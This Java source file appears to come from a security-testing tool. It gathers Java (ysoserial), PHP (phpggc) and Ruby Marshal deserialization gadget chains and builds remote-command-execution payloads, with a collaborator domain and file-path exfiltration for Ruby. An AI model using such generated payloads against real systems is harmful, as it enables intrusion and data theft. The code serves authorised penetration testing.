package com.b3xal.headeranalyzer.deser;

import java.util.List;

/**
 * Unified front-end to all three gadget sources: Java (ysoserial), PHP (native generators), and Ruby
 * (pre-generated blobs loaded from resources). Used by {@link DeserializationExploitDialog} to list
 * available signatures/chains, generate payloads, and handle the cross-language command-injection +
 * length-prefix encoding that each path requires.
 */
public final class GadgetPayloadStore {
    private GadgetPayloadStore() {}

    public enum Language { JAVA, PHP, RUBY; }

    public record ChainInfo(Language lang, String id, String description) {}

    public record PayloadResult(byte[] bytes, String error) {
        public boolean ok() { return bytes != null; }
    }

    /** All available signatures/chains across all three languages, sorted by lang then id. */
    public static List<ChainInfo> available() {
        List<ChainInfo> all = new java.util.ArrayList<>();

        for (String name : YsoserialBridge.payloadNames()) {
            all.add(new ChainInfo(Language.JAVA, name, "ysoserial: " + name));
        }

        for (String name : RubyMarshalStore.chainNames()) {
            all.add(new ChainInfo(Language.RUBY, name, "Ruby Marshal: " + name));
        }

        // TODO: add PHP chains
        return all;
    }

    /** Build the named chain/signature with the analyst's command. Returns raw serialized bytes,
     * never base64/encoded (PayloadEncoder handles that). */
    public static PayloadResult build(Language lang, String id, String command, String collaboratorDomain) {
        return build(lang, id, command, collaboratorDomain, null);
    }

    /** Build the named chain/signature with the analyst's command and optional file path (for Ruby exfil). */
    public static PayloadResult build(Language lang, String id, String command, String collaboratorDomain, String filePath) {
        return switch (lang) {
            case JAVA -> {
                // Use bundled ysoserial-all.jar for payload generation
                var result = YsoserialBridge.build(id, command);
                yield new PayloadResult(result.bytes(), result.error());
            }
            case PHP -> {
                // rCeChAiN's own phpggc invocation shape: `phpggc <chain> exec '<command>'`.
                var result = PhpGgcBridge.build(id, "exec", command);
                yield new PayloadResult(result.bytes(), result.error());
            }
            case RUBY -> {
                try {
                    byte[] bytes = RubyMarshalStore.build(id, collaboratorDomain, filePath, command);
                    yield new PayloadResult(bytes, null);
                } catch (Exception ex) {
                    yield new PayloadResult(null, "Ruby build failed: " + ex.getMessage());
                }
            }
        };
    }
}
